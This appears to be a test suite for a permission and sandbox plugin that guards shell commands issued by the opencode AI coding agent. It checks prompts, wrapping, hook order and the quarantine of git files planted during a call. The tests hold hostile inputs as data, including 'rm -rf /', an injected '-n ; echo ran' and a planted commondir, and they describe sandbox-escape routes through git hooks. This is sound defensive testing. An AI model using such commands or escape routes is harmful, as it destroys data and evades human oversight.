  // than bash without being marked): nothing is allowed without a prompt under dash. The shell
  // is left alone, and the prompt says what to change.
  for (const config of [undefined, { sandbox: false }]) {
    test(`r4 15: sh that is dash asks, with the sandbox ${config ? "off" : "on"}, and says to use bash`, async (t) => {
      const dash = which("dash");
      if (!dash) return t.skip("no dash here");
      const sh = link("dash", "sh", dash);
      for (const command of ["echo hello", "ls", "git status"]) {
        const { permission, shell } = await call(await start(config), command, { shell: sh });
        assert.equal(permission.effect, "ask", command);
        assert.match(permission.message, /shell here is dash.*bash/s, command);
        assert.equal(shell.shell, sh, "the shell is left as it is");
        assert.equal(shell.command, asWritten(command));
        assert.equal(shell.env.AUTOMODE_COMMAND, undefined);
      }
    });
  }
  test("r4 15: dash under its own name asks too", async (t) => {
    const dash = which("dash");
    if (!dash) return t.skip("no dash here");
    const { permission, shell } = await call(await start(), "ls", { shell: dash });
    assert.equal(permission.effect, "ask");
    assert.equal(shell.shell, dash);
  });
  // The log says why a command the rules allow was asked about after all.
  test("r4 15: the log records an allowed command that asked for want of its shell, with the reason", async (t) => {
    const dash = which("dash");
    if (!dash) return t.skip("no dash here");
    const log = path.join(stateDir, "decisions.jsonl");
    fs.rmSync(log, { force: true });
    const { permission } = await call(await start(), "ls", { shell: dash });
    assert.equal(permission.effect, "ask");
    const miss = fs.readFileSync(log, "utf8").trim().split("\n").map((line) => JSON.parse(line)).find((entry) => entry.sandboxMiss);
    assert.ok(miss, "a sandboxMiss record");
    assert.equal(miss.effect, "ask");
    assert.equal(miss.command, "ls");
    assert.match(miss.reason, /would be allowed .*shell here is dash/s);
  });
  test("r3 37: sh that is bash, through a chain of links like /etc/alternatives, is wrapped", async () => {
    const bash = which("bash")!;
    const alt = link("alternatives", "sh", bash);
    const sh = link("chain", "sh", alt);
    const { permission, shell } = await call(await start(), "ls", { shell: sh });
    assert.equal(permission.effect, "allow", permission.message);
    assert.ok(wrappedAs(shell, "sh"), shell.shell);
  });
  for (const name of ["busybox", "mksh", "ksh", "yash", "zsh", "posh"]) {
    test(`r3 37: sh that is ${name} asks`, async () => {
      const sh = link(`as-${name}`, "sh", other(name));
      const { permission, shell } = await call(await start(), "ls", { shell: sh });
      assert.equal(shell.shell, sh);
      assert.equal(permission.effect, "ask");
      assert.match(permission.message, /could not be sandboxed/);
    });
  }
  test("r3 37: a shell named bash that is another program asks", async () => {
    const bash = link("fake-bash", "bash", other("zsh"));
    const { permission, shell } = await call(await start(), "ls", { shell: bash });
    assert.equal(shell.shell, bash);
    assert.equal(permission.effect, "ask");
  });
  test("r3 37: bash is still wrapped", async () => {
    const { permission, shell } = await call(await start(), "ls", { shell: "/bin/bash" });
    assert.equal(permission.effect, "allow", permission.message);
    assert.ok(wrapped(shell));
  });
  test("r3 37: the wrapper has no zsh link to stand in for", () => {
    const build: string = JSON.parse(fs.readFileSync(path.join(ROOT, "package.json"), "utf8")).scripts["build:sandbox"];
    const links = /for s in ([^;]*);/.exec(build)?.[1].split(" ");
    assert.deepEqual(links, ["bash", "sh"], build);
  });
});

// Round 4, finding 16: an allow is an allow of the text canon.ts printed, and that text is what
// the shell runs. Sandboxed, the wrapper takes it from AUTOMODE_COMMAND in place of the command
// opencode hands it; with the sandbox off the shell is handed it as its command. Where neither
// can be done the allow asks.
describe("r4 16: what was judged is what runs", () => {
  const which = (name: string) => ["/usr/bin", "/bin"].map((d) => path.join(d, name)).find((p) => fs.existsSync(p));
  const run = (shell: { shell: string; command: string; env: Record<string, string | undefined> }) => spawnSync(shell.shell, ["-c", shell.command], { cwd: project, env: shell.env as NodeJS.ProcessEnv, encoding: "utf8" });
  test("the wrapper is handed the printed text, and runs it in place of the command", async () => {
    const command = 'echo "a  b" # said twice\necho {x,y}{1..2}';
    const { shell, permission } = await call(await start(), command);
    assert.equal(permission.effect, "allow", permission.message);
    assert.ok(wrapped(shell));
    assert.equal(shell.command, command, "opencode keeps the command as issued: its own rules and its record read that");
    assert.equal(shell.env.AUTOMODE_COMMAND, "echo 'a  b'\necho x1 x2 y1 y2");
    assert.equal(run(shell).stdout, "a  b\nx1 x2 y1 y2\n");
    // Whatever opencode's `-c` argument holds, the judged text is what runs.
    const other = spawnSync(shell.shell, ["-c", "echo not this"], { cwd: project, env: shell.env as NodeJS.ProcessEnv, encoding: "utf8" });
    assert.equal(other.stdout, "a  b\nx1 x2 y1 y2\n", other.stderr);
  });
  test("the command's own environment does not hold the text", async () => {
    const { shell } = await call(await start(), "env | grep -c AUTOMODE_ || true");
    // `env` asks (it prints the environment); use the wrapper directly with the same plan.
    const { shell: plain } = await call(await start(), "echo ok");
    const r = spawnSync(plain.shell, ["-c", "x"], { cwd: project, env: { ...plain.env, AUTOMODE_COMMAND: "echo [${AUTOMODE_COMMAND:-unset}][${AUTOMODE_SHELL:-unset}]" } as NodeJS.ProcessEnv, encoding: "utf8" });
    assert.equal(r.stdout, "[unset][unset]\n", r.stderr);
    assert.equal(shell.env.AUTOMODE_COMMAND, undefined, "a command that asks gets no text");
  });
  test("the wrapper runs nothing when its arguments are not the ones the text stands in for", async () => {
    const { shell } = await call(await start(), "echo ok");
    for (const args of [["-x", "-c", "echo ok"], ["-c", "echo ok", "extra"], ["script.sh"], ["-c"]]) {
      const r = spawnSync(shell.shell, args, { cwd: project, env: shell.env as NodeJS.ProcessEnv, encoding: "utf8" });
      assert.equal(r.status, 126, `${args.join(" ")}: ${r.stdout}${r.stderr}`);
      assert.equal(r.stdout, "");
    }
    const dashed = spawnSync(shell.shell, ["-c", "x"], { cwd: project, env: { ...shell.env, AUTOMODE_COMMAND: "-n ; echo ran" } as NodeJS.ProcessEnv, encoding: "utf8" });
    assert.equal(dashed.status, 126, dashed.stderr);
    assert.doesNotMatch(dashed.stdout, /ran/);
  });
  test("a command that cannot be printed asks, and says so", async () => {
    const { shell, permission } = await call(await start(), 'echo "$(cat <<EOF\n(\nEOF)" ; ls ; echo "\nEOF\n)"');
    assert.equal(permission.effect, "ask");
    assert.match(permission.message, /cannot be printed back.*heredoc line that starts with the delimiter/s);
    assert.equal(shell.shell, "/bin/bash");
    assert.equal(shell.env.AUTOMODE_COMMAND, undefined);
  });
  test("two identical commands issued together share one printed text and are both sandboxed", async () => {
    const host = await start();
    const command = "echo {a,b}";
    await host.tool({ tool: "shell", sessionID: "s1", messageID: "m9", id: "x1", input: { command } });
    await host.tool({ tool: "shell", sessionID: "s1", messageID: "m9", id: "x2", input: { command } });
    const shells = [1, 2].map(() => ({ command, cwd: project, timeout: 120000, shell: "/bin/bash", env: baseEnv() as Record<string, string | undefined> }));
    for (const shell of shells) await host.shell(shell);
    for (const shell of shells) assert.equal(shell.env.AUTOMODE_COMMAND, "echo a b");
    for (const id of ["x1", "x2"]) {
      const permission: any = { sessionID: "s1", action: "shell", resources: [command], source: { type: "tool", messageID: "m9", id }, effect: "allow" };
      await host.permission(permission);
      assert.equal(permission.effect, "allow", permission.message);
    }
  });
  test("under dash every command asks, text that relies on bash and plain text alike", async (t) => {
    const dash = which("dash");
    if (!dash) return t.skip("no dash here");
    const dir = path.join(tmp, "r4-16-dash");
    fs.mkdirSync(dir, { recursive: true });
    const sh = path.join(dir, "sh");
    fs.rmSync(sh, { force: true });
    fs.symlinkSync(dash, sh);
    for (const command of ["echo {a,b}", "[[ -d . ]] && ls", "cat <<< x", "ls &> out.txt", "echo 'a  b'; ls"]) {
      const { shell, permission } = await call(await start(), command, { shell: sh });
      assert.equal(permission.effect, "ask", command);
      assert.match(permission.message, /shell here is dash/, command);
      assert.equal(shell.shell, sh, command);
      assert.equal(shell.env.AUTOMODE_COMMAND, undefined, command);
    }
    // The same text under bash is fine.
    assert.equal((await call(await start(), "echo {a,b}")).permission.effect, "allow");
  });
  test("with the sandbox off the shell is handed the printed text as its command", async () => {
    const command = "echo {a,b}  # c";
    const { shell, permission } = await call(await start({ sandbox: false }), command);
    assert.equal(permission.effect, "allow", permission.message);
    assert.equal(shell.shell, "/bin/bash", "no wrapper");
    assert.equal(shell.command, "echo a b");
    assert.equal(shell.env.AUTOMODE_COMMAND, undefined);
    assert.equal(run(shell).stdout, "a b\n");
  });
  test("with the sandbox off an allow asks when its shell is not one the checks model", async () => {
    const { shell, permission } = await call(await start({ sandbox: false }), "ls", { shell: "/usr/bin/zsh" });
    assert.equal(permission.effect, "ask");
    assert.match(permission.message, /could not be handed the text that was judged/);
    assert.equal(shell.command, asWritten("ls"));
  });
  test("with the sandbox off an allow asks when no shell came for it", async () => {
    const { permission } = await call(await start({ sandbox: false }), "ls", { noShell: true });
    assert.equal(permission.effect, "ask");
  });
  test("with the sandbox off a command that asks keeps its text", async () => {
    const command = "sudo  ls  # x";
    const { shell, permission } = await call(await start({ sandbox: false }), command);
    assert.equal(permission.effect, "ask");
    assert.equal(shell.command, asWritten(command));
  });
  // Found by the round 4 cross-check (both reading reviews): with the sandbox off, a call whose
  // first shell was handed the printed text stayed allowed when a later shell for the same
  // command was left as written. Which shell is whose cannot be told, so neither may run on an
  // allow, as with the sandbox on.
  for (const [what, other] of [
    ["from another session", { sessionID: "s2", shell: "/bin/bash" }],
    ["under a shell the checks do not model", { sessionID: "s1", shell: "/usr/bin/zsh" }],
  ] as const) {
    test(`with the sandbox off an allow asks once a later shell for the same command, ${what}, is left as written`, async () => {
      const host = await start({ sandbox: false });
      const command = "echo {a,b}";
      const newShell = (shell: string) => ({ command, cwd: project, timeout: 120000, shell, env: baseEnv() as Record<string, string | undefined> });
      await host.tool({ tool: "shell", sessionID: "s1", messageID: "m9", id: "u1", input: { command } });
      const first = newShell("/bin/bash");
      await host.shell(first);
      assert.equal(first.command, "echo a b", "the first shell is handed the printed text");
      await host.tool({ tool: "shell", sessionID: other.sessionID, messageID: "m9", id: "u2", input: { command } });
      const second = newShell(other.shell);
      await host.shell(second);
      assert.equal(second.command, asWritten(command), "the second shell is left as written");
      const permission: any = { sessionID: "s1", action: "shell", resources: [command], source: { type: "tool", messageID: "m9", id: "u1" }, effect: "allow" };
      await host.permission(permission);
      assert.equal(permission.effect, "ask", permission.message);
      assert.match(permission.message, /could not be handed the text that was judged/);
    });
  }
  test("the decision log holds the command as issued and the text that runs", async () => {
    await call(await start(), "echo {a,b}  # c");
    const lines = fs.readFileSync(path.join(stateDir, "decisions.jsonl"), "utf8").trim().split("\n").map((l) => JSON.parse(l));
    const entry = lines.findLast((l) => l.command === "echo {a,b}  # c");
    assert.equal(entry?.runs, "echo a b");
    assert.equal(entry?.printed, undefined);
  });
});

// Round 4, finding 37: index.ts cites opencode 2.2.7 for the order of its three hooks for one
// call: tool.execute.before, shell.create.before, permission.evaluate. In any other order an
// allow must not stand: the shell that runs would not be the one that was sandboxed.
describe("r4 37: the hooks in another order than opencode 2.2.7's", () => {
  const command = "echo ordered";
  const newShell = () => ({ command, cwd: project, timeout: 120000, shell: "/bin/bash", env: baseEnv() as Record<string, string | undefined> });
  const evaluate = async (host: Host, id: string) => {
    const permission: any = { sessionID: "s1", action: "shell", resources: [command], source: { type: "tool", messageID: "m7", id }, effect: "allow" };
    await host.permission(permission);
    return permission;
  };
  for (const config of [undefined, { sandbox: false }]) {
    const mode = config ? "sandbox off" : "sandbox on";
    test(`${mode}: the permission is evaluated before the shell is created: asks, and the later shell is left alone`, async () => {
      const host = await start(config);
      await host.tool({ tool: "shell", sessionID: "s1", messageID: "m7", id: "o1", input: { command } });
      const permission = await evaluate(host, "o1");
      assert.equal(permission.effect, "ask", permission.message);
      const shell = newShell();
      await host.shell(shell);
      assert.equal(shell.shell, "/bin/bash");
      assert.equal(shell.command, asWritten(command));
      assert.equal(shell.env.AUTOMODE_COMMAND, undefined);
    });
    test(`${mode}: the shell is created before the tool hook: left alone, and the allow asks`, async () => {
      const host = await start(config);
      const shell = newShell();
      await host.shell(shell);
      assert.equal(shell.shell, "/bin/bash");
      assert.equal(shell.command, asWritten(command));
      await host.tool({ tool: "shell", sessionID: "s1", messageID: "m7", id: "o2", input: { command } });
      const permission = await evaluate(host, "o2");
      assert.equal(permission.effect, "ask", permission.message);
    });
    test(`${mode}: the permission is evaluated with no tool hook before it: asks`, async () => {
      const host = await start(config);
      const permission = await evaluate(host, "o3");
      assert.equal(permission.effect, "ask", permission.message);
      assert.match(permission.message, /not a tool call the plugin saw start/);
    });
    test(`${mode}: the call is over before its permission is evaluated: asks`, async () => {
      const host = await start(config);
      await host.tool({ tool: "shell", sessionID: "s1", messageID: "m7", id: "o4", input: { command } });
      await host.after({ tool: "shell", sessionID: "s1", messageID: "m7", id: "o4", input: { command }, status: "completed", result: { content: [] } });
      const shell = newShell();
      await host.shell(shell);
      assert.equal(shell.shell, "/bin/bash", "a shell that comes after the call is over is not this call's");
      const permission = await evaluate(host, "o4");
      assert.equal(permission.effect, "ask", permission.message);
    });
    test(`${mode}: opencode 2.2.7's order allows`, async () => {
      const { permission } = await call(await start(config), command);
      assert.equal(permission.effect, "allow", permission.message);
    });
  }
});

// Round 3, finding 40, through the plugin's hooks: one allowed shell call (decision and plan) walks
// each root once, and so does one edit.
describe("r3 40: the plugin walks each root once per call", () => {
  test("r3 40: an allowed shell call", async () => {
    const host = await start();
    await call(host, "ls"); // the session's first call takes the snapshot
    walkCount.clear();
    const { permission, shell } = await call(host, "ls");
    assert.equal(permission.effect, "allow", permission.message);
    assert.ok(wrapped(shell));
    const counts = Object.fromEntries(walkCount);
    assert.equal(counts[project], 1, JSON.stringify(counts));
    for (const [root, n] of Object.entries(counts)) assert.equal(n, 1, `${root} walked ${n} times`);
  });
  test("r3 40: an edit", async () => {
    const host = await start();
    walkCount.clear();
    const permission: any = { sessionID: "s40", action: "edit", resources: ["src/a.ts"], effect: "allow" };
    await host.permission(permission);
    assert.equal(permission.effect, "allow");
    assert.deepEqual(Object.fromEntries(walkCount), { [project]: 1 });
  });
});

// Round 4, finding 21 (decision 1), through the plugin's hooks: the check of `commondir` and
// `config.worktree` belongs to one call, from the moment its shell may start to its end.
describe("r4 21: the per-call check of a git-only call, through the hooks", () => {
  // A repository in the temp directory: writable in every sandbox, and no part of the project,
  // so nothing but a call's own check looks at it.
  const other = path.join(tmp, "r4-21-other");
  const control = path.join(other, ".git", "config.worktree");
  const quarantined = (dir: string) => fs.readdirSync(dir).filter((n) => n.startsWith("automode-quarantine-"));
  const over = (host: Host, c: { id: string }, sessionID: string) => host.after({ tool: "shell", sessionID, messageID: "m1", id: c.id, status: "completed" });
  before(() => void execFileSync("git", ["init", "-q", other]));
  afterEach(() => {
    for (const dir of [path.join(other, ".git"), path.join(project, ".git")]) {
      fs.rmSync(path.join(dir, "config.worktree"), { force: true });
      for (const name of quarantined(dir)) fs.rmSync(path.join(dir, name));
    }
  });
  after(() => fs.rmSync(other, { recursive: true, force: true }));

  test("r4 21: a call still running after 500 later calls is checked when it completes", async () => {
    const host = await start({ useClassifier: false });
    const c = await call(host, `git -C ${other} status`, { sessionID: "r4-21-long" });
    assert.equal(c.permission.effect, "allow", c.permission.message);
    // Calls that are over at once (denied), enough to fill the table of calls.
    for (let i = 0; i < 501; i++) await host.tool({ tool: "shell", sessionID: "r4-21-long", messageID: "m1", id: `filler-${i}`, input: { command: "rm -rf /" } });
    fs.writeFileSync(control, "[core]\n");
    await over(host, c, "r4-21-long");
    assert.equal(fs.existsSync(control), false, "renamed before the completion hook returns");
    assert.equal(quarantined(path.dirname(control)).length, 1);
  });

  test("r4 21: a completion compares the record of its own call, not that of another call still running", async () => {
    const host = await start({ useClassifier: false });
    const early = await call(host, `git -C ${other} status`, { sessionID: "r4-21-two" });
    // The user's own, after the first call started and before the second.
    fs.writeFileSync(control, "[core]\n");
    const late = await call(host, `git -C ${other} status --short`, { sessionID: "r4-21-two" });
    assert.equal(late.permission.effect, "allow", late.permission.message);
    await over(host, late, "r4-21-two");
    assert.ok(fs.existsSync(control), "there before the call that completed started");
    await over(host, early, "r4-21-two");
    assert.equal(fs.existsSync(control), false, "it appeared while the first call ran");
  });

  test("r4 21: a call whose record of a git directory cannot be made asks, with the reason", async () => {
    const host = await start({ useClassifier: false });
    const command = `git -C ${other} log --oneline`;
    await host.tool({ tool: "shell", sessionID: "r4-21-closed", messageID: "m1", id: "closed-1", input: { command } });
    const shell = { command, cwd: project, timeout: 120000, shell: "/bin/bash", env: baseEnv() as Record<string, string | undefined> };
    await host.shell(shell);
    assert.ok(wrapped(shell));
    // opencode's own verdict is ask here: the message must be the plugin's all the same.
    const permission: any = { sessionID: "r4-21-closed", action: "shell", resources: [command], source: { type: "tool", messageID: "m1", id: "closed-1" }, effect: "ask" };
    const original = fs.lstatSync;
    fs.lstatSync = ((p: fs.PathLike, ...rest: unknown[]) => {
      if (String(p) === control) throw Object.assign(new Error(`EACCES: permission denied, lstat '${p}'`), { code: "EACCES" });
      return (original as (...args: unknown[]) => unknown)(p, ...rest);
    }) as typeof fs.lstatSync;
    try {
      await host.permission(permission);
    } finally {
      fs.lstatSync = original;
    }
    assert.equal(permission.effect, "ask");
    assert.match(permission.message, /would be allowed.*a git directory it could write cannot be looked into.*EACCES/);
  });
});

// Round 4, finding 21 (decision 1): a push also works in the repository it pushes to.
describe("r4 21: a push to a repository on this machine, through the hooks", () => {
  const dest = path.join(tmp, "r4-21-dest.git");
  const g = (...args: string[]) => execFileSync("git", ["-C", project, ...args], { stdio: ["ignore", "pipe", "pipe"] });
  before(() => {
    execFileSync("git", ["init", "-q", "--bare", dest]);
    g("-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "--allow-empty", "-m", "to push");
    g("remote", "add", "r4local", dest);
  });
  after(() => {
    g("remote", "remove", "r4local");
    fs.rmSync(dest, { recursive: true, force: true });
  });
  // Your own allow rule: the rules ask about every push otherwise.
  const allowing = () => start({ useClassifier: false, rules: { allow: ["git push r4local *"] } });

  test("r4 21: the destination is writable for the push, its hooks and config are not, and the push works", async () => {
    const { permission, shell } = await call(await allowing(), "git push r4local HEAD:refs/heads/pushed", { sessionID: "r4-21-push" });
    assert.equal(permission.effect, "allow", permission.message);
    assert.ok(wrapped(shell));
    assert.ok(list(shell.env, "AUTOMODE_PIN").includes(dest));
    assert.ok(!list(shell.env, "AUTOMODE_RO").includes(dest));
    for (const name of ["hooks", "config"]) assert.ok(list(shell.env, "AUTOMODE_RO").includes(path.join(dest, name)), name);
    const r = spawnSync(shell.shell, ["-c", shell.command], { cwd: project, env: shell.env as NodeJS.ProcessEnv, encoding: "utf8", timeout: 30_000 });
    assert.equal(r.status, 0, r.stderr);
    assert.equal(execFileSync("git", ["--git-dir", dest, "rev-parse", "refs/heads/pushed"], { encoding: "utf8" }), execFileSync("git", ["-C", project, "rev-parse", "HEAD"], { encoding: "utf8" }));
  });

  test("r4 21: a commondir planted in the destination while the push runs is renamed when it completes, and the session pauses", async () => {
    const host = await allowing();
    const c = await call(host, "git push r4local HEAD:refs/heads/again", { sessionID: "r4-21-plant" });
    assert.equal(c.permission.effect, "allow", c.permission.message);
    // No hook and no config of the destination is involved: whatever in the push's sandbox can
    // write the destination's git directory can write this file. A plain write stands in for it.
    const planted = path.join(dest, "commondir");
    const r = spawnSync(c.shell.shell, ["-c", c.shell.command], { cwd: project, env: { ...c.shell.env, AUTOMODE_COMMAND: `printf '/tmp/elsewhere\\n' > ${planted}` } as NodeJS.ProcessEnv, encoding: "utf8", timeout: 30_000 });
    try {
      assert.equal(r.status, 0, r.stderr);
      assert.ok(fs.existsSync(planted), "the push's sandbox could write it");
      await host.after({ tool: "shell", sessionID: "r4-21-plant", messageID: "m1", id: c.id, status: "completed" });
      assert.equal(fs.existsSync(planted), false);
      const saved = fs.readdirSync(dest).find((n) => n.startsWith("automode-quarantine-commondir-"));
      assert.ok(saved);
      const next = await call(host, "ls", { sessionID: "r4-21-plant" });
      assert.equal(next.permission.effect, "ask");
      assert.ok(next.permission.message.includes(planted) && next.permission.message.includes(saved), next.permission.message);
    } finally {
      fs.rmSync(planted, { force: true });
      for (const n of fs.readdirSync(dest)) if (n.startsWith("automode-quarantine-")) fs.rmSync(path.join(dest, n));
    }
  });

  test("r4 21: a push to a repository outside the project, the allowed paths and the temp directories asks, naming it", async () => {
    const outside = path.join(home, "r4-21-outside.git");
    execFileSync("git", ["init", "-q", "--bare", outside]);
    g("remote", "add", "r4outside", outside);
    try {
      const host = await start({ useClassifier: false, rules: { allow: ["git push r4outside *"] } });
      const { permission, shell } = await call(host, "git push r4outside HEAD:refs/heads/pushed", { sessionID: "r4-21-outside" });
      assert.equal(permission.effect, "ask");
      assert.ok(!wrapped(shell));
      assert.match(permission.message, new RegExp(`the sandbox could not be prepared: the push goes to ${outside} on this machine.*read-only`));
    } finally {
      g("remote", "remove", "r4outside");
      fs.rmSync(outside, { recursive: true, force: true });
    }
  });
});

// Round 4, group C, fifth pass, through the plugin's hooks.
describe("r4 fifth pass: the URL a command names, one walk per root, approvals and resumes", () => {
  const sid = (name: string) => `r4-fifth-${name}`;
  const over = (host: Host, c: { id: string }, sessionID: string) => host.after({ tool: "shell", sessionID, messageID: "m1", id: c.id, status: "completed" });
  const dotGit = path.join(project, ".git");
  const quarantined = () => fs.readdirSync(dotGit).filter((n) => n.startsWith("automode-quarantine-"));
  const resume = () => {
    const file = path.join(stateDir, "resume");
    fs.writeFileSync(file, "");
    touchResume(file);
  };
  afterEach(() => {
    for (const name of ["config.worktree", "commondir", ...quarantined()]) fs.rmSync(path.join(dotGit, name), { force: true });
  });

  test("r4 12: an ssh URL on the command line asks, and the prompt says it is the agent", async () => {
    const host = await start({ useClassifier: false });
    const { permission, shell } = await call(host, "git ls-remote git@host.invalid:o/r.git", { sessionID: sid("ssh-url") });
    assert.equal(permission.effect, "ask");
    assert.ok(!wrapped(shell));
    assert.match(permission.message, /cannot work in the sandbox: git would need your ssh agent/);
    // An https URL with no helper for it runs sandboxed, without the agent.
    const plain = await call(host, "git ls-remote https://example.invalid/o/r.git", { sessionID: sid("ssh-url") });
    assert.equal(plain.permission.effect, "allow", plain.permission.message);
    assert.ok(wrapped(plain.shell));
  });

  test("r4 30: with an allowed path inside the project, an allowed shell call walks each root once", async () => {
    const nested = path.join(project, "vendor-allowed");
    fs.mkdirSync(nested, { recursive: true });
    try {
      const host = await start({ useClassifier: false, allowedPaths: [nested] });
      await call(host, "ls", { sessionID: sid("walks") }); // the session's first call takes the snapshot
      walkCount.clear();
      const { permission, shell } = await call(host, "ls", { sessionID: sid("walks") });
      assert.equal(permission.effect, "allow", permission.message);
      assert.ok(wrapped(shell));
      assert.ok(list(shell.env, "AUTOMODE_RW").includes(nested));
      const counts = Object.fromEntries(walkCount);
      assert.equal(counts[project], 1, JSON.stringify(counts));
      assert.equal(counts[nested], 1, JSON.stringify(counts));
      for (const [root, n] of Object.entries(counts)) assert.equal(n, 1, `${root} walked ${n} times`);
      // An edit, too.
      walkCount.clear();
      const permissionEdit: any = { sessionID: sid("walks-edit"), action: "edit", resources: ["src/a.ts"], effect: "allow" };
      await host.permission(permissionEdit);
      assert.equal(permissionEdit.effect, "allow");
      for (const [root, n] of walkCount) assert.equal(n, 1, `edit: ${root} walked ${n} times`);
    } finally {
      fs.rmSync(nested, { recursive: true, force: true });
    }
  });

  test("r4 21: an approval seen only when its call completes closes with it: the next git-only calls do not ask", async () => {
    const host = await start({ useClassifier: false });
    const asked = await call(host, "git sparse-checkout set src", { sessionID: sid("sparse") });
    assert.equal(asked.permission.effect, "ask");
    // The user approved and the command ran; no reply event reached the plugin before the hook.
    fs.writeFileSync(path.join(dotGit, "config.worktree"), "[core]\n\tsparseCheckout = true\n");
    await over(host, asked, sid("sparse"));
    for (const command of ["git status", "git diff", "ls"]) {
      const next = await call(host, command, { sessionID: sid("sparse") });
      assert.equal(next.permission.effect, "allow", `${command}: ${next.permission.message}`);
      await over(host, next, sid("sparse"));
    }
    assert.ok(fs.existsSync(path.join(dotGit, "config.worktree")), "what the approved command wrote is left");
  });

  test("r4 21: a quarantined commondir the user puts back and resumes with is named as it is once, and then stays accepted", async () => {
    const host = await start({ useClassifier: false });
    const c = await call(host, "git status", { sessionID: sid("restore") });
    assert.equal(c.permission.effect, "allow", c.permission.message);
    const file = path.join(dotGit, "commondir");
    fs.writeFileSync(file, ".\n");
    await over(host, c, sid("restore"));
    assert.equal(fs.existsSync(file), false, "renamed when the call completed");
    const [aside] = quarantined();
    assert.ok(aside);
    assert.equal((await call(host, "ls", { sessionID: sid("restore") })).permission.effect, "ask");
    // The user looks, decides it is theirs, puts it back and resumes.
    fs.renameSync(path.join(dotGit, aside), file);
    resume();
    // The pause named the path as it was then, moved away. What is there at the resume was not
    // shown as it is: it is named once more, and the next resume takes it in (seventh pass).
    const again = await call(host, "ls", { sessionID: sid("restore") });
    assert.equal(again.permission.effect, "ask");
    assert.match(again.permission.message, /\.git\/commondir appeared/);
    assert.ok(fs.existsSync(file), "the file the user put back was renamed again");
    resume();
    for (const command of ["ls", "git status", "git diff", "ls"]) {
      const next = await call(host, command, { sessionID: sid("restore") });
      assert.equal(next.permission.effect, "allow", `${command}: ${next.permission.message}`);
      await over(host, next, sid("restore"));
      assert.ok(fs.existsSync(file), `${command}: the file the user put back was renamed again`);
    }
  });
});

describe("r4 sixth pass: a local push with a hook, push hooks under a relative hooks path, a resume, what a shell inherits, a command too long for the wrapper", () => {
  const sid = (name: string) => `r4-sixth-${name}`;
  const over = (host: Host, c: { id: string }, sessionID: string) => host.after({ tool: "shell", sessionID, messageID: "m1", id: c.id, status: "completed" });
  const g = (...args: string[]) => execFileSync("git", ["-C", project, ...args], { stdio: ["ignore", "pipe", "pipe"] });
  const dotGit = path.join(project, ".git");
  const quarantined = () => fs.readdirSync(dotGit).filter((n) => n.startsWith("automode-quarantine-"));
  const resume = () => {
    const file = path.join(stateDir, "resume");
    fs.writeFileSync(file, "");
    touchResume(file);
  };
  afterEach(() => {
    for (const name of ["commondir", ".husky", ...quarantined()]) fs.rmSync(path.join(dotGit, name), { recursive: true, force: true });
  });

  test("r4 25: a push to a repository on this machine that has a receive-side hook asks, and says which hook", async () => {
    const dest = path.join(tmp, "r4-sixth-dest.git");
    execFileSync("git", ["init", "-q", "--bare", dest]);
    g("-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "--allow-empty", "-m", "to push");
    g("remote", "add", "r6local", dest);
    try {
      // Your own allow rule: the rules ask about every push otherwise.
      const host = await start({ useClassifier: false, rules: { allow: ["git push r6local *"] } });
      const plain = await call(host, "git push r6local HEAD:refs/heads/one", { sessionID: sid("push") });
      assert.equal(plain.permission.effect, "allow", plain.permission.message);
      assert.ok(wrapped(plain.shell));
      // A path on this machine: no agent, whatever the session's remotes were.
      assert.ok(list(plain.shell.env, "AUTOMODE_HIDE").includes(path.join(home, ".ssh")), "~/.ssh is hidden whole");
      fs.writeFileSync(path.join(dest, "hooks", "post-receive"), "#!/bin/sh\nexit 0\n", { mode: 0o755 });
      const hooked = await call(host, "git push r6local HEAD:refs/heads/two", { sessionID: sid("push") });
      assert.equal(hooked.permission.effect, "ask");
      assert.ok(!wrapped(hooked.shell));
      assert.match(hooked.permission.message, /has a post-receive hook .*it would run inside this call's sandbox.*an approved run happens outside the sandbox/);
    } finally {
      g("remote", "remove", "r6local");
      fs.rmSync(dest, { recursive: true, force: true });
    }
  });

  test("r4 21: what a git-only call leaves where a push would run hooks from is renamed when it completes, and the session pauses", async () => {
    // What husky sets.
    fs.mkdirSync(path.join(project, ".husky", "_"), { recursive: true });
    g("config", "core.hooksPath", ".husky/_");
    try {
      const host = await start({ useClassifier: false });
      const c = await call(host, "git status", { sessionID: sid("hooks") });
      assert.equal(c.permission.effect, "allow", c.permission.message);
      assert.equal(fs.existsSync(path.join(dotGit, ".husky")), false, "the plan made the hook manager's directory inside .git");
      // While the call runs: what a hook inside it could write into the writable `.git`.
      fs.mkdirSync(path.join(dotGit, ".husky", "_"), { recursive: true });
      fs.writeFileSync(path.join(dotGit, ".husky", "_", "pre-receive"), "#!/bin/sh\nexit 0\n", { mode: 0o755 });
      await over(host, c, sid("hooks"));
      assert.equal(fs.existsSync(path.join(dotGit, ".husky")), false, "renamed when the call completed");
      assert.equal(quarantined().filter((n) => n.startsWith("automode-quarantine-hooks-")).length, 1);
      const next = await call(host, "ls", { sessionID: sid("hooks") });
      assert.equal(next.permission.effect, "ask");
      assert.match(next.permission.message, /\.git\/\.husky appeared \(a push into the repository would run hooks from it\) and was moved to /);
    } finally {
      g("config", "--unset", "core.hooksPath");
      fs.rmSync(path.join(project, ".husky"), { recursive: true, force: true });
    }
  });

  test("r4 21: a resume names what else appeared while the session was paused; a second resume takes it in", async () => {
    const host = await start({ useClassifier: false });
    const planted = path.join(project, "r4-sixth-planted");
    assert.equal((await call(host, "ls", { sessionID: sid("resume") })).permission.effect, "allow");
    execFileSync("git", ["init", "-q", planted]);
    try {
      const paused = await call(host, "ls", { sessionID: sid("resume") });
      assert.equal(paused.permission.effect, "ask");
      assert.match(paused.permission.message, /r4-sixth-planted\/\.git appeared/);
      // While it is paused: something no prompt has shown.
      fs.writeFileSync(path.join(dotGit, "commondir"), ".\n");
      resume();
      const again = await call(host, "ls", { sessionID: sid("resume") });
      assert.equal(again.permission.effect, "ask", "the resume took in a commondir nobody was shown");
      assert.match(again.permission.message, /\.git\/commondir appeared/);
      assert.doesNotMatch(again.permission.message, /r4-sixth-planted/);
      assert.equal((await call(host, "ls", { sessionID: sid("resume") })).permission.effect, "ask", "paused until resumed again");
      await new Promise((r) => setTimeout(r, 10));
      resume();
      for (const command of ["ls", "git status"]) {
        const next = await call(host, command, { sessionID: sid("resume") });
        assert.equal(next.permission.effect, "allow", `${command}: ${next.permission.message}`);
        await over(host, next, sid("resume"));
      }
    } finally {
      fs.rmSync(planted, { recursive: true, force: true });
    }
  });

  // bash's own variables that change how it reads a command, with values a user may have.
